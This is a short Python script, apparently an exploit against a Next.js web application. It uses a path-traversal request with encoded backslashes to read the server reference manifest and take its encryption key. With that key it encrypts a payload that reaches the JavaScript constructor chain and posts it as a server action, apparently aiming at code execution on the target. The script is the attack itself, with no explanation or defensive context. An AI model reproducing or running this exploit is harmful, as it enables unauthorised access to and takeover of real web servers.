import base64, os, requests
from cryptography.hazmat.primitives.ciphers.aead import AESGCM

def run(target, build):
    r = requests.get(target + "/_next/data/" + build + "/..%5c..%5cserver-reference-manifest.json")
    key = base64.b64decode(r.json()["encryptionKey"])
    iv = os.urandom(12)
    blob = AESGCM(key).encrypt(iv, b'1:{}\n0:["$1:constructor:constructor"]\n', None)
    requests.post(target, files={"$ACTION_REF_1": (None, ""), "$ACTION_1:2": (None, base64.b64encode(iv + blob))})
